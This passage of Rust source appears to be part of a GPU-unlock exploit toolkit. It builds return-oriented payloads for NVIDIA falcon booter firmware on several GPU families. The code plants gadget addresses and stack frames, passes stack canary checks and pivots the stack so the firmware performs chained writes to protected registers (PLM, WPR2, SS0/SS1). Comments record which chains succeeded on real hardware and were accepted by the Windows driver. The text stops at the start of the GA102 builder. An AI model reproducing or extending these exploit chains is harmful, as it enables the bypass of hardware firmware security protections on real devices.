    /// 0x8E18/0x8E08 release the TU102 pivot grafts), 0x1BDC (register
    /// restore via 0x10AA) and 0x1CDD (mailbox publish) before halting.
    ///
    /// Why TU116 can inherit where TU102 could not: TU102's equivalent
    /// completion owns no call at its entry (frame 6 leaves exactly 8
    /// words and 0xD27's pc slot needs sp+0x20), while TU116's 0x7E62
    /// entry itself performs the descent. This is the GA102/AD102
    /// pattern (return into the family's stock completion) reached via
    /// the booter's own call, not a graft.
    ///
    /// Interp: the chain-replay lane must seed the 0x8E04 service table
    /// header (value 1) or D66 rejects the read with status 0x1A; seeded,
    /// the whole completion runs (7,337 steps) to `exit`. mbox0 = 5 is
    /// the completion's own status and is NOT gated by the loader's
    /// TU10x verdict (SS0/SS1 or PLM-open decide there).
    StockCompletion,
}

fn synth_six_tu10x(
    writes: &[(u32, u32)],
    exit_pc: u32,
    exit_arg: Option<u32>,
    exit: SixExit,
    r3_entry: bool,
) -> Vec<u8> {
    let writes = six_pad(writes);
    let mut p = vec![0u8; V67_SIZE];
    let fill = 0x4A7u32.to_le_bytes();
    for w in p.chunks_exact_mut(4) {
        w.copy_from_slice(&fill);
    }
    let mut put = |off: u32, v: u32| {
        let o = off as usize;
        assert!(o + 4 <= V67_SIZE, "six-tu10x word {off:#x} outside the image");
        p[o..o + 4].copy_from_slice(&v.to_le_bytes());
    };
    put(0x1100, 7);
    if r3_entry {
        // Field-proven $r3 dispatch (the V67 fill-sled / FF38 contract):
        // r3 @+0, V1 @+8, A1 @+0xC, pc @+0x14. The 2026-12-09 #286 round
        // proved TU116's dispatch is this pop, not the FF40-$r2 variant:
        // the latter enters with r3=fill -> canary fail (mbox0=0x47).
        put(0xF938, 0x6140); // entry r3 = canary pointer
        put(0xF940, writes[0].1); // entry r1 = V1
        put(0xF944, writes[0].0); // entry r0 = A1
    } else {
        // FF40-$r2 dispatch (the falsified TU102 six-direct layout): the
        // r3 slot at 0xF938 stays fill, so the write body's canary check
        // fails on silicon (mbox0=0x47, no writes, no halt).
        put(0xF944, writes[0].1); // r1 = V1
        put(0xF948, writes[0].0); // r0 = A1
    }
    put(0xF94C, 0x10B9); // pc -> write body
    // frames 1..5 @FF50+0x18k: the writer tail ($r3 0x4, stride 0x18)
    // self-delivers V/A from the popped r1/r0 slots
    for k in 0..5u32 {
        let base = 0xF950 + 0x18 * k;
        put(base, 0x6140); // frame k: r3 (the body's canary-check pointer)
        put(base + 0x14, 0x10B9); // frame k: ret -> write body
    }
    put(0xF9C8, 0x6140); // frame 6: r3 (the body's canary-check pointer)
    match exit {
        SixExit::Cascade => {
            // frame 6: r0 = 1, pc -> the 0x1f89 shuffle (r10<-r0) whose
            // continuation pops frame 7 in the $r2 shape
            put(0xF9D4, 1); // frame 6: r0 = 1 (the completion argument)
            put(0xF9DC, 0x1F89); // frame 6: ret -> shuffle + $r2 pop
            // frame 7 @FFE0 ($r2 shape: 3 regs popped, sp+=4, pc read at
            // +0x10): pc -> the clean handoff exit
            put(0xF9F0, exit_pc);
            if let Some(v) = exit_arg {
                // the TU116 exit tail (0x7eaa) reads its cleanup argument
                // from [sp+8] = DMEM 0xFFF8 (TU102 constructs r10=3
                // internally)
                put(0xF9F8, v);
            }
        }
        SixExit::PlainRetHop => {
            // frame 6's r1/r0 slots stay fill (unused by the hop): pc ->
            // plain ret, then the planted word @F9E0 is the exit pc
            put(0xF9DC, 0x802F); // frame 6: ret -> plain ret
            put(0xF9E0, exit_pc); // plain-ret pc source: the exit gadget
        }
        SixExit::StockTail => {
            unreachable!("StockTail is the TU102 FF38 contract only");
        }
        SixExit::StackPivot => {
            unreachable!("StackPivot is the TU102 FF38 contract only");
        }
        SixExit::StockCompletion => {
            // TU116's own completion block (see SixExit::StockCompletion).
            // Frame 6's pop lands sp = 0xFFE0 and pc = 0x7E62; everything
            // after that is the booter's stock sequence, including the
            // lcall 0xD66 descent that makes the frame fit.
            put(0xF9DC, 0x7E62);
        }
    }
    // slots: write-1 rides the entry pop (r1@FF44=V1, r0@FF48=A1), frames
    // 1..5 carry writes 2..6 in their popped r1/r0 slots (+8/+0xC)
    for k in 1..6usize {
        let base = 0xF950 + 0x18 * (k as u32 - 1);
        put(base + 8, writes[k].1); // r1 = V_{k+1}
        put(base + 0xC, writes[k].0); // r0 = A_{k+1}
    }
    p
}

/// The TU102 six-write payload, DEFAULT since 2026-12-03: the
/// six-stackpivot construction (FF38 six-write dispatch + the full pivot
/// terminal with the 0xD27 PRI cleanup). Field result: the TU106 bench
/// accepted the six-write unlock state into Windows with this terminal,
/// while the byte-identical six writes with the stocktail terminal were
/// GSP-rejected (docs/evidence/tu106-six-stackpivot-1203/report.md).
/// The old 0x6521 SE/CSB cascade (`synth_six_tu102_r3`) is retired
/// (small-WPR dispatch shift, attempts 12-14 FIELD-FAILED); the
/// stocktail variant stays for the historical control only.
pub fn synth_six_tu102(writes: &[(u32, u32)]) -> Vec<u8> {
    synth_six_tu102_r3_stackpivot(writes)
}

/// TU102 six-write chain, recipes.c FF38-$r3 dispatch contract (2026-12-02
/// correction, supersedes the FF40-$r2 base): the silicon dispatch pop is
/// the stock $r3-form at sp=0xFF38 — r3 @+0, r1/V @+8, r0/A @+C, pc @+0x14.
/// Evidence: attempt12 (sixwrite) GREEN on the bench-day build and
/// attempt14 (six-stockflow) GREEN with CANARY-PRE a=0xcbd walk evidence
/// (the raw logs contradict the old "12-14 all failed" narrative); the
/// 2026-12-01 FF40-$r2 planting was FALSIFIED (rounds #1/#2 zero-write +
/// never-halt) and round #4's fixed sampler caught the death mechanism:
/// mbox0=0x47 at sample 2 = the canary-fail spin (the __stack_chk_fail
/// gadget writes 0x47 then self-loops — the FF40 entry leaves r3 = fill
/// instead of 0x6140, so the first canary check fails and nothing halts).
/// Ported verbatim from tests/recipes6_probe.rs synth_recipes_tu102
/// (interp-green end to end). Write-1's A/V live IN the entry frame.
pub fn synth_six_tu102_r3(writes: &[(u32, u32)]) -> Vec<u8> {
    synth_six_tu102_r3_exit(writes, SixExit::Cascade)
}

pub fn synth_six_tu102_r3_hop(writes: &[(u32, u32)]) -> Vec<u8> {
    synth_six_tu102_r3_exit(writes, SixExit::PlainRetHop)
}

/// TU102 FF38 six-write chain with the pivot's PROVEN stock terminal
/// (2026-12-02): after write 6, frame 6 routes to the stock mailbox
/// publisher 0x1CDD (mbox0 <- 0) and parks at 0x7C43. Replaces round
/// #5's 0x6521 SE/CSB cascade (spun past the canaries) and the
/// interp-only plain-ret hop with the terminal pair the field-proven
/// CMP50 stockflow uses. Interp-green, and FIELD-GREEN on the TU106
/// bench (2026-12-02 round #9): WITNESS-TU10X read back the final
/// marker pair 0x1488=0xc0de0003 / 0x148c=0xc0de0033 (six writes in
/// chain order), mbox0=0, and the core halted - the grafted 0x7C43
/// ladder reached `exit` @0x7D34.
pub fn synth_six_tu102_r3_stocktail(writes: &[(u32, u32)]) -> Vec<u8> {
    synth_six_tu102_r3_exit(writes, SixExit::StockTail)
}

/// TU102 FF38 six-write chain with the FULL pivot terminal (2026-12-02;
/// FIELD-GREEN 2026-12-03): writes 1..5 on the field-green FF38
/// contract, then the pivot's own 0x5FF/0x64EC stack pivot onto the CMP50
/// secondary stack at DMEM 0xC100, where write 6 is delivered by the stock
/// slot grammar and the terminal runs VERBATIM: 0x5FF -> 0xD27 (both 0xB9C
/// service writes) -> 0xCBD -> 0x1CDD (mbox0 = 0) -> 0x7C43 park. Unlike
/// StockTail the cleanup is complete; unlike the plain pivot the FF38
/// chain (five in-window writes) is retained.
///
/// Field verdict (TU106 1f07, payload d662cc05..., 2026-12-03): six
/// writes read back exactly (FEAT_PLM/SS0/SS1/WPR2/0x1488), mbox0 = 0,
/// core halted, WPR2 left canonical, Windows GSP ACCEPTED the state.
/// The stocktail control (same dispatch, same six write bytes, 68-byte
/// payload diff confined to the terminal) was rejected -> the 0xD27 PRI
/// release is the variable. Interp pinned by
/// recipes6_probe::synth_six_tu102_stackpivot_replays_green.
pub fn synth_six_tu102_r3_stackpivot(writes: &[(u32, u32)]) -> Vec<u8> {
    synth_six_tu102_r3_exit(writes, SixExit::StackPivot)
}

/// TU102 N-stop four-write paradigm (2026-12-02, the no-pivot design for
/// families that have neither a stack-pivot carrier nor a reverse jump):
/// the six-write grammar's FF38-$r3 frame chain, stopped after N = 1..=4
/// in-window writes, with the pinned golden b0ec9029's own stock handoff
/// terminal in the last frame:
///
///   write N's tail pops the terminal frame (DMEM 0xFF50+0x18(N-1),
///   = 0xFF98 at N=4) and reads pc = 0x802F (the verified plain ret);
///   the ret pops 0x7EA4 (the next word) and lands sp = frame+0x1C
///   (0xFFB4 at N=4), where the stock golden terminal runs:
///   0xCCB selector-3 PRI cleanup -> 0x1CDD mailbox publish -> 0x7C43
///   park -> `exit` @0x7D34 = CPUCTL HALT.
///
/// No stack pivot, no reverse jump, no secondary stack: the terminal is
/// the golden's own and the frame chain simply runs out two frames
/// earlier than the six-write Cascade.
///
/// FIELD-RED 2026-12-02 (TU106 1f07, the bench witness payload
/// 3b0efd47...): the four writes all landed (FEAT_PLM=0xffffffff +
/// 0x1480/0x1484/0x1488 witnesses), but the 0xCCB selector-3 readback
/// compare mismatched the held service slot and published mbox0=0x35;
/// the 0xD27 release writes never ran. The golden's own shift includes
/// the token prefix that quiesces that slot, so the 0x7EA4 terminal is
/// not transplantable on its own. The interpreter now models the held
/// ACR/PRI slots (0x8E0C..=0x8E18 read nonzero until a write-type call
/// releases them), so this construction replays to the field-consistent
/// mbox0=0x35 instead of the old false-green 0x1A. Not usable as a
/// stock-ending 4-write; use the 0x5FF -> 0xD27 pivot tail (TU102) or
/// reconstruct the token prefix.
pub fn synth_four_tu102_r3_golden(writes: &[(u32, u32)]) -> Vec<u8> {
    assert!(
        !writes.is_empty() && writes.len() <= FOUR_MAX_WRITES,
        "the four-write grammar takes 1..={} writes (got {})",
        FOUR_MAX_WRITES,
        writes.len()
    );
    let mut p = vec![0u8; V67_SIZE];
    let fill = 0x4A7u32.to_le_bytes();
    for w in p.chunks_exact_mut(4) {
        w.copy_from_slice(&fill);
    }
    let mut put = |off: u32, v: u32| {
        let o = off as usize;
        assert!(
            o + 4 <= V67_SIZE,
            "four-tu102 word {off:#x} outside the image"
        );
        p[o..o + 4].copy_from_slice(&v.to_le_bytes());
    };
    put(0x1100, 7);
    put(0xF938, 0x6140); // entry r3 = canary pointer (the $r3 dispatch pop)
    put(0xF940, writes[0].1); // entry r1 = V1
    put(0xF944, writes[0].0); // entry r0 = A1
    put(0xF94C, 0x10B9); // entry pc -> write body
    let n = writes.len();
    // Carrier frames: write k+1 rides frame k at DMEM 0xFF50+0x18k.
    for k in 1..n {
        let base = 0xF950 + 0x18 * (k as u32 - 1);
        put(base, 0x6140); // r3 (the body's canary pointer)
        put(base + 8, writes[k].1); // r1 = V_{k+1}
        put(base + 0xC, writes[k].0); // r0 = A_{k+1}
        put(base + 0x14, 0x10B9); // pc -> the next write body
    }
    // Terminal frame: only r3 is live; the writer tail's pc is the plain
    // ret, and the ret's pc source (the next word) is the golden exit.
    let s = 0xF950 + 0x18 * (n as u32 - 1);
    put(s, 0x6140);
    put(s + 0x14, 0x802F); // verified plain ret
    put(s + 0x18, 0x7EA4); // golden stock handoff terminal
    p
}

/// TU116 N-stop four-write paradigm (2026-12-02): the six-write v3
/// $r2@FF40 frame chain, stopped after N = 1..=4 writes, with the TU116
/// stock handoff twin in the last frame - the same terminal the
/// six-write Cascade uses, translated two 0x18 frames down:
///
///   write N's tail pops the terminal frame (0xFF50+0x18(N-1),
///   = 0xFF98 at N=4) with r0 = 1 and pc = 0x1F89 (the shuffle:
///   r10 <- r0); the shuffle's $r2 pop reads its pc at +0x10 = 0x7E9A
///   and the cleanup argument (3) at +0x18; 0x7E9A (r0 <- r10;
///   lbra 0x7EAA) runs the TU116 cleanup and reaches the TU116 exit.
///
/// Geometry: the six-write terminal's proven layout translated by
/// -0x30; at N=4 the exit runs at sp = 0xFFC4, 0x3C below the DMEM top.
/// No stack pivot / reverse jump - the 16-series has neither, and this
/// construction needs neither. Interp green on the TU116_image_dbg +
/// TU116_sec_plain splice with the 4-write research set: four writes in
/// order, cleanup ack (0xD100 = 0x18E04 -> 0xD400), mbox0 = 1,
/// reason=exit. FIELD-UNPROVEN - replay-green only, no TU11x silicon
/// round yet.
pub fn synth_four_tu11x(writes: &[(u32, u32)]) -> Vec<u8> {
    synth_four_tu11x_terminal(writes, false)
}

/// TU116 N-stop four-write + the WRITE-ONLY 0xD27 PRI cleanup terminal (H2
/// fix, 2026-12-06): identical write chain to `synth_four_tu11x`, but the
/// last frame routes to 0xD27 (two 0xB9C write-type service submits:
/// D100=0x8E18/D200=0 and D100=0x8E08/D200=0xC2 - the same release the TU102
/// stackpivot grafts) BEFORE the 0x7E9A park exit. The park exit alone skips
/// this release (the TU116 analogue of the TU102 stocktail defect, H2: the
/// missing 0xD27 PRI cleanup is the sole driver-rejection root cause). 0xD27
/// is write-only (zero read-type queries) so it cannot spin on a starved
/// doorbell; the four-write headroom (terminal sp=0xFFB0 at N=4) hosts its
/// canary [sp+0x1c]=0xFFCC and pc [sp+0x20]=0xFFD0 under the DMEM top, where
/// the ss 2-write lane (sp=0xFFF0) overflowed. r4=0 at the terminal is
/// trace-confirmed (the write body leaves it clear), so the second service
/// id = r4+(r1<<6)+0x8E08 = 0x8E08 with r1=0. Replay-green target; FIELD-UNPROVEN.
pub fn synth_four_tu11x_d27(writes: &[(u32, u32)]) -> Vec<u8> {
    synth_four_tu11x_terminal(writes, true)
}

fn synth_four_tu11x_terminal(writes: &[(u32, u32)], d27: bool) -> Vec<u8> {
    assert!(
        !writes.is_empty() && writes.len() <= FOUR_MAX_WRITES,
        "the four-write grammar takes 1..={} writes (got {})",
        FOUR_MAX_WRITES,
        writes.len()
    );
    let mut p = vec![0u8; V67_SIZE];
    let fill = 0x4A7u32.to_le_bytes();
    for w in p.chunks_exact_mut(4) {
        w.copy_from_slice(&fill);
    }
    let mut put = |off: u32, v: u32| {
        let o = off as usize;
        assert!(
            o + 4 <= V67_SIZE,
            "four-tu11x word {off:#x} outside the image"
        );
        p[o..o + 4].copy_from_slice(&v.to_le_bytes());
    };
    put(0x1100, 7);
    // Entry frame @DMEM 0xFF38, the field-proven $r3 dispatch pop (the same
    // contract the V67 fill-sled ss golden uses): r3 @+0, V1 @+8, A1 @+0xC,
    // pc @+0x14. The 2026-12-09 #286 field round falsified the old FF40-$r2
    // layout (V1@0xF944 / A1@0xF948, no 0x6140 at the r3 slot): silicon
    // enters the write body with r3 = fill, the first canary check fails,
    // mbox0=0x47, PLM stays 0xffffff8f, no halt. The sim hid this because
    // detect_lane hardcoded r3=0x6140 for the FF40 lane.
    put(0xF938, 0x6140); // entry r3 = canary pointer
    put(0xF940, writes[0].1); // entry r1 = V1
    put(0xF944, writes[0].0); // entry r0 = A1
    put(0xF94C, 0x10B9); // entry pc -> write body
    let n = writes.len();
    // Carrier frames: write k+1 rides frame k at DMEM 0xFF50+0x18k.
    for k in 1..n {
        let base = 0xF950 + 0x18 * (k as u32 - 1);
        put(base, 0x6140); // r3 (the body's canary pointer)
        put(base + 8, writes[k].1); // r1 = V_{k+1}
        put(base + 0xC, writes[k].0); // r0 = A_{k+1}
        put(base + 0x14, 0x10B9); // pc -> the next write body
    }
    let s = 0xF950 + 0x18 * (n as u32 - 1);
    if d27 {
        // Last frame -> 0xD27 write-only cleanup. r3/r2/r1 are the service
        // operands; r4=0 is inherited from the write body (trace-confirmed).
        put(s, 0x8E18); // r3 = first service id
        put(s + 4, 0xC2); // r2 = second service value
        put(s + 8, 0); // r1 = 0 (the <<6 term of the second id)
        put(s + 0xC, 0); // r0 (0xD27 overwrites it; dead)
        put(s + 0x14, 0xD27); // pc -> the write-only PRI cleanup
        // 0xD27 entry sp = DMEM s+0x618. Mirror the TU102 stackpivot terminal
        // (0xD27 -> 0xCBD token -> 0x1CDD publisher -> clean exit), skipping
        // the park exit's 0x1BDC + r0-dependent branch (fragile under the
        // 0xD27 sp shift; its r0==0 path enters the 0x7c25 CPUCTL-poll halt
        // the interp does not model). 0x1CDD's return slot = its entry sp.
        put(s + 0x2C, 0); // 0xD27 epilogue r0 pop -> 0xCBD r10 = mbox0 value 0
        put(s + 0x38, 0xCBD); // 0xD27 epilogue pc -> token (DMEM s+0x638)
        put(s + 0x50, 0x1CDD); // 0xCBD pop4 pc -> publisher (DMEM s+0x650)
        put(s + 0x54, 0x7EC6); // 0x1CDD return pc -> exit (DMEM s+0x654)
    } else {
        // Terminal frame: r0 = 1 is the shuffle argument; the shuffle frame
        // at +0x18 carries its pc at +0x10 and the cleanup argument at +0x18.
        put(s, 0x6140);
        put(s + 0xC, 1); // r0 = 1 (the shuffle argument)
        put(s + 0x14, 0x1F89); // pc -> the shuffle (r10 <- r0)
        put(s + 0x18 + 0x10, 0x7E9A); // shuffle $r2 pc -> the TU116 exit
        put(s + 0x18 + 0x18, 3); // cleanup argument
    }
    p
}

/// AD102 N-stop four-write paradigm (2026-12-02): the six-write Ada
/// grammar (writer body 0x257E, $r3 entry at sp=0xFF3C, canary 0x5F50,
/// frames at 0xFF54+0x18k), stopped after N = 1..=4 writes, with the
/// stock Ada marker terminal in the last frame:
///
///   write N's tail pops the terminal frame (0xFF54+0x18(N-1),
///   = 0xFF9C at N=4) with r0 = the stock marker 0x67B00001 and
///   pc = 0x7A02 (r10 <- r0); the gadget's pc source at +0x20 is
///   0x31B5 (mailbox publish I[0x1000] = marker) and +0x24 is 0x771E
///   (the stock DMEM scrub + clean exit).
///
/// Pure -0x30 translation of the FIELD-PROVEN AD107 six-write terminal
/// (G614JV, 2026-11-30); at N=4 the exit runs at sp = 0xFFC4, 0x3C below
/// the DMEM top. No stack pivot / reverse jump is involved. Interp green
/// on AD102_image_dbg + AD102_sec_plain with the native four-write Ada
/// chain (WPR_CFG/FBPA/WPR/PLM): four writes in order, mbox0 =
/// 0x67B00001, reason=exit. FIELD-UNPROVEN as a four-write payload (the
/// six-write form is field-proven; the native four-write mode is the
/// separate 44c36b2d grammar).
pub fn synth_four_ad102(writes: &[(u32, u32)]) -> Vec<u8> {
    assert!(
        !writes.is_empty() && writes.len() <= FOUR_MAX_WRITES,
        "the four-write grammar takes 1..={} writes (got {})",
        FOUR_MAX_WRITES,
        writes.len()
    );
    let mut p = vec![0u8; V67_SIZE];
    let fill = AD_FILL.to_le_bytes();
    for w in p.chunks_exact_mut(4) {
        w.copy_from_slice(&fill);
    }
    let mut put = |off: u32, v: u32| {
        let o = off as usize;
        assert!(
            o + 4 <= V67_SIZE,
            "four-ad102 word {off:#x} outside the image"
        );
        p[o..o + 4].copy_from_slice(&v.to_le_bytes());
    };
    put(0x1100, 7);
    put(0xF93C, 0x5F50); // entry r3 = canary pointer (the $r3 dispatch pop)
    put(0xF944, writes[0].1); // entry r1 = V1
    put(0xF948, writes[0].0); // entry r0 = A1
    put(0xF950, 0x257E); // entry pc -> write body
    let n = writes.len();
    // Carrier frames: write k+1 rides frame k at DMEM 0xFF54+0x18k.
    for k in 1..n {
        let base = 0xF954 + 0x18 * (k as u32 - 1);
        put(base, 0x5F50); // r3 (the body's canary pointer)
        put(base + 8, writes[k].1); // r1 = V_{k+1}
        put(base + 0xC, writes[k].0); // r0 = A_{k+1}
        put(base + 0x14, 0x257E); // pc -> the next write body
    }
    // Terminal frame: r0 = the stock marker; the marker gadget 0x7A02
    // (r10 <- r0) reads its pc source at +0x20 and the clean exit at +0x24.
    let s = 0xF954 + 0x18 * (n as u32 - 1);
    put(s, 0x5F50);
    put(s + 0xC, MARKER_AD102); // completion marker (r0)
    put(s + 0x14, 0x7A02); // pc -> the stock marker gadget
    put(s + 0x20, 0x31B5); // marker gadget: publish I[0x1000]
    put(s + 0x24, 0x771E); // HS clean exit
    p
}

fn synth_six_tu102_r3_exit(writes: &[(u32, u32)], exit: SixExit) -> Vec<u8> {
    let writes = six_pad(writes);
    let mut p = vec![0u8; V67_SIZE];
    let fill = 0x4A7u32.to_le_bytes();
    for w in p.chunks_exact_mut(4) {
        w.copy_from_slice(&fill);
    }
    let mut put = |off: u32, v: u32| {
        let o = off as usize;
        assert!(o + 4 <= V67_SIZE, "six-r3 word {off:#x} outside the image");
        p[o..o + 4].copy_from_slice(&v.to_le_bytes());
    };
    put(0x1100, 7);
    put(0xF938, 0x6140); // entry r3 = canary pointer (the $r3 dispatch pop)
    put(0xF940, writes[0].1); // entry r1 = V1
    put(0xF944, writes[0].0); // entry r0 = A1
    put(0xF94C, 0x10B9); // entry pc -> write body
    for k in 0..5u32 {
        let base = 0xF950 + 0x18 * k;
        put(base, 0x6140); // frame k: r3
        put(base + 0x14, 0x10B9); // frame k: pc -> write body
    }
    match exit {
        SixExit::Cascade => {
            put(0xF9C8, 0x6140); // frame 6: r3
            put(0xF9D4, 3); // frame 6: r0 = 3 (the 0xccb cleanup argument)
            put(0xF9DC, 0x6521); // frame 6: ret -> SE/CSB handshake
            put(0xF9E0, 0x7F27); // cleanup gadget
            put(0xF9EC, 0x0CCB); // cleanup: final pass
            put(0xF9F0, 0x7EA4); // HS clean handoff exit
        }
        SixExit::PlainRetHop => {
            // PlainRetHop (2026-12-02, after round #6 proved the six writes
            // land on silicon): frame 6 -> plain ret (0x802F), the planted
            // word @F9E0 is the exit pc. The 0x7EA4 exit reads its cleanup
            // argument from r10 (r0 <- r10, r10 = 3, lcall 0xccb) - r10 is
            // whatever the writer body left: the writer's post-write readback
            // helper (0x8031) returns with r10 = the written VALUE (seen in
            // the recipes6 probe), so write 6's VALUE must itself be 3 for the
            // cleanup to receive its argument. Callers that need the hop pad
            // the chain with (addr, 3) as write 6 (six_pad repeats the last
            // entry, so pass ..., (x, 3) as the tail).
            put(0xF9C8, 0x6140); // frame 6: r3
            put(0xF9DC, 0x802F); // frame 6: ret -> plain ret
            put(0xF9E0, 0x7EA4); // plain-ret pc source: the exit gadget
        }
        SixExit::StockTail => {
            // Pivot terminal pair (field-proven in the 10w stockflow):
            // 0x1CDD publishes mailbox 0 <- r10 (the writer body's exit
            // state leaves r10 = 0) and returns through the pc word at the
            // entry sp (0xFFE0) into the stock park loop 0x7C43, which
            // publishes 0x10100 = 0x101 and spins. See SixExit::StockTail
            // for why the upstream 0x5FF/0xD27 links cannot be hosted in
            // the 8 words left above sp.
            put(0xF9C8, 0x6140); // frame 6: r3
            put(0xF9DC, 0x1CDD); // frame 6: ret -> stock mailbox publisher
            put(0xF9E0, 0x7C43); // publisher's return pc -> stock park loop
        }
        SixExit::StackPivot => {
            // Writes 1..5 stay on the field-green FF38 contract. The fifth
            // frame (0xFFB0, popped by write 5's tail) is repurposed as the
            // pivot entry: its pc slot (DMEM 0xFFC4) holds 0x5FF, exactly
            // the word the field-proven pivot plants there.
            put(0xF9C4, 0x5FF); // frame 5: pc -> pop7 (entry sp = 0xFFC8)
            // 0x5FF frame @DMEM 0xFFC8 (the pivot's proven layout): the
            // pop7 pops r6..r0 from 0xFFC8..0xFFE0, skips the pad at
            // 0xFFE4, and reads its pc at 0xFFE8. r6 = the secondary stack
            // top; r5..r0 are dead (0x64EC rewrites sp before using any).
            put(0xF9C8, 0xC100); // r6 = the CMP50 secondary stack top
            put(0xF9E4, 0x4A7); // pad (skipped by the +4 imm)
            put(0xF9E8, 0x64EC); // `mov $sp $r6` + canary + ret via [0xC104]
            // Secondary block @DMEM 0xC100 (payload 0xBB00) = the CMP50
            // stock-slot grammar (trace-verified byte geometry) carrying
            // write 6, followed by the pivot's own terminal layout:
            //
            //   0xC100 canary slot (0x64EC compares it with [0x6140])
            //   0xC104 0x64EC's ret target (0x5FF)
            //   0xC108 0x5FF pop7: r0 (@0xC120) = V6, pad, pc (@0xC128)
            //          = 0xCBD token
            //   0xC12C 0xCC8 pop4: r0 (@0xC138) = A6, pad, pc (@0xC140)
            //          = 0x1F89
            //   0xC144 0x1F96 pop3 (dead), pad, pc (@0xC154) = 0x10AA
            //          (full writer prologue: its tail frame is its own
            //          mpush block at 0xC144..0xC150, pad @0xC154 - the
            //          body's canary store - and pc @0xC158)
            //   0xC158 writer-tail pc -> 0x5FF D27 bootstrap
            //   0xC15C 0x5FF pop7 -> 0xD27 with r3 = 0x8E18, r4 = 0x0
            //          (the second service address = r4 + 0x8E08),
            //          r2 = 0xC2, pc (@0xC17C)
            //   0xC180 0xD27 frame (r5..r0, skipped @0xC198, canary
            //          @0xC19C, pc @0xC1A0 = 0xCBD)
            //   0xC1A4 0xCBD token (0xCC8 pop4, pad, pc @0xC1B8 = 0x1CDD)
            //   0xC1BC 0x1CDD return pc = 0x7C43 (and the r0 slot @0xC1C0)
            //
            // Every untouched word is the uniform fill (0x4A7), which is
            // also [0x6140] and thus every canary here.
            let (a6, v6) = writes[5];
            put(0xBB00, 0x4A7); // [0xC100] canary slot for 0x64EC
            put(0xBB04, 0x5FF); // [0xC104] 0x64EC ret target
            put(0xBB20, v6); // [0xC120] V6 (0x5FF r0)
            put(0xBB28, 0xCBD); // [0xC128] 0x5FF pc -> token
            put(0xBB38, a6); // [0xC138] A6 (0xCC8 r0)
            put(0xBB40, 0x1F89); // [0xC140] token pc -> form-args
            put(0xBB54, 0x10AA); // [0xC154] form pc -> full writer
            put(0xBB58, 0x5FF); // [0xC158] writer tail -> D27 bootstrap
            put(0xBB64, 0); // [0xC164] r4 = 0 (second addr base)
            put(0xBB68, 0x8E18); // [0xC168] r3 = first service addr
            put(0xBB6C, 0xC2); // [0xC16C] r2 = second service value
            put(0xBB70, 0); // [0xC170] r1 = 0 (the <<6 term of addr2)
            put(0xBB7C, 0xD27); // [0xC17C] bootstrap pc -> cleanup
            put(0xBB80, 0); // [0xC180] 0xD27 frame r5
            put(0xBB84, 0); // [0xC184] r4
            put(0xBB88, 0); // [0xC188] r3
            put(0xBB8C, 0); // [0xC18C] r2
            put(0xBB90, 0); // [0xC190] r1
            put(0xBB94, 0); // [0xC194] r0 pop -> token r10 (the published mbox0 value)
            put(0xBB9C, 0x4A7); // [0xC19C] 0xD27 canary slot
            put(0xBBA0, 0xCBD); // [0xC1A0] 0xD27 pc -> token
            put(0xBBA4, 0); // [0xC1A4] token frame r3
            put(0xBBA8, 0); // [0xC1A8] r2
            put(0xBBAC, 0); // [0xC1AC] r1
            put(0xBBB0, 0); // [0xC1B0] token frame r0 (popped after r10 is set)
            put(0xBBB8, 0x1CDD); // [0xC1B8] token pc -> publisher
            put(0xBBBC, 0x7C43); // [0xC1BC] publisher return pc -> park
        }
        SixExit::StockCompletion => {
            unreachable!("StockCompletion is the TU116 FF38 contract only");
        }
    }
    // In-window A/V slots: writes 2..k ride the five 0x18-stride frames.
    // StackPivot keeps only four of them (write 6 moves to the secondary
    // unit); every other exit uses all five.
    let in_window_frames = if exit == SixExit::StackPivot { 4 } else { 5 };
    for k in 1..=in_window_frames {
        let base = 0xF950 + 0x18 * (k as u32 - 1);
        put(base + 8, writes[k].1); // r1 = V_{k+1}
        put(base + 0xC, writes[k].0); // r0 = A_{k+1}
    }
    p
}

/// TU102 six-write chain, MERGED exit (2026-12-01): the v3 $r2@FF40
/// dispatch contract (silicon-anchored by the green stockflow 10w) with
/// the gpu-unlock 3.0.0-beta plain-ret exit hop swapped in - the two
/// public TU102 six-write derivations (ours FIELD-FAILED at the FF38
/// dispatch, theirs unreleased-on-branch) contribute one half each.
/// FIELD-UNPROVEN: interp-seeded walk only (tests/recipes6_probe.rs),
/// bench pending.
pub fn synth_six_tu102_direct(writes: &[(u32, u32)]) -> Vec<u8> {
    synth_six_tu10x(writes, 0x7EA4, None, SixExit::PlainRetHop, false)
}

/// TU11x (TU116) six-write chain: the TU102 v3 dispatch contract with the
/// terminal swapped to the TU116 stock completion block (2026-12-03).
/// Shape-verified on TU116_sec_plain (2026-11-30): body 0x10b9 / shuffle
/// 0x1f89 / cleanup entry 0x1bdc (= TU102 0xccb) / writer tail 0x10ff all
/// decode instruction-identical. The previous Cascade terminal jumped to
/// the exit twin 0x7e9a directly, skipping the stock PRI/service release;
/// the new terminal enters the booter's own completion at 0x7e62, whose
/// `lcall 0xd66` supplies the stack descent (the one thing TU116 has and
/// the FF38 tail lacks), then runs the native 0x8E04/0x8E14/0x8E18/0x8E08
/// service sequence, the 0xccb selector/D27 fall-through, the 0x1bdc
/// register restore and the 0x1cdd mailbox publish to `exit`.
/// Replay-pinned on TU116_image_dbg[..0x100]+sec_plain with the 0x8e04
/// service header seeded (tests/recipes6_probe.rs). FIELD-UNPROVEN: no
/// TU11x silicon round yet.
pub fn synth_six_tu11x(writes: &[(u32, u32)]) -> Vec<u8> {
    // 2026-12-09 (#286): the TU116 dispatch pop is the $r3 form, not the
    // v3 FF40-$r2 form. The four/two-d27 probe falsified FF40 on silicon
    // (r3=fill -> canary fail, mbox0=0x47, no write); this gate shares the
    // contract and is re-anchored with it. Its stock-completion terminal
    // remains FIELD-DEAD (read-type doorbells starve pre-driver), so the
    // six gate stays a research payload; the write-only d27 terminal is
    // the field-directed one.
    synth_six_tu10x(writes, 0x7E62, None, SixExit::StockCompletion, true)
}

/// GA102 six-write chain (fill 0x19c, entry = the $r3 epilogue 0x1156
/// at sp=0xff3c - the published 0x686 does not decode in this build,
/// body = 0x1110). Frame 6 pivots (0x699e, mpopaddret $r0 -0x1344) to
/// free DMEM 0xeca4, where a 0x860 frame dynamically reads 0x8e18 via
/// 0x0d52's 0xd03 helper (r5=0xff forces the mismatch at 0x0da9) and
/// runs 0x0d52's release body 0x0dae (via 0x84c8, `mov r10 r0`, to clear
/// the r10=0x35 left by the 0x0ddf mismatch path before 0x0dae), then
/// exits cleanly at 0x81ee.
pub fn synth_six_ga102(writes: &[(u32, u32)]) -> Vec<u8> {
    let writes = six_pad(writes);
